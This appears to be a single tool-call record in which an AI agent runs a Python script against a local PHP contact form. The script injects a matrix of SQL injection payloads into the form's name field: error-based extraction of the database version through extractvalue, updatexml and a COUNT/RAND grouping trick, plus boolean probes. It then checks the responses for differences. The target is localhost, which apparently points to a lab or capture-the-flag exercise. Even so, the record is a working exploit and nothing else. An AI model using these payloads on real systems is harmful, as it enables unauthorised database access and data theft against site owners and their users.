# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport urllib.request, urllib.parse, time\nurl='http://127.0.0.1:32867/send.php'\ndef post(d):\n    data=urllib.parse.urlencode(d).encode()\n    t=time.time()\n    try:\n        r=urllib.request.urlopen(url, data=data)\n        b=r.read().decode(errors='replace')\n        return ('Contact sent successfully' in b), round(time.time()-t,2), len(b)\n    except Exception as e:\n        return 'ERR', round(time.time()-t,2), str(e)[:80]\nbase={'email':'a@b.com','fullname':'test','phone':'123','subject':'t'}\nprint('base', post(base))\n# 全字段多payload矩阵：报错型 + 布尔型\npayloads=[\n \"test' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x3a,(SELECT VERSION()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- \",\n \"test' AND extractvalue(1,concat(0x3a,(SELECT VERSION())))-- \",\n \"test' AND updatexml(1,concat(0x3a,(SELECT VERSION())),1)-- \",\n \"test' OR (SELECT 1)=1-- \",\n \"test' AND EXISTS(SELECT 1)-- \",\n]\nfor p in payloads:\n    d=dict(base); d['fullname']=p\n    print(repr(p[:60]), post(d))\nPY"},"identifier":"error_based_matrix"}
```

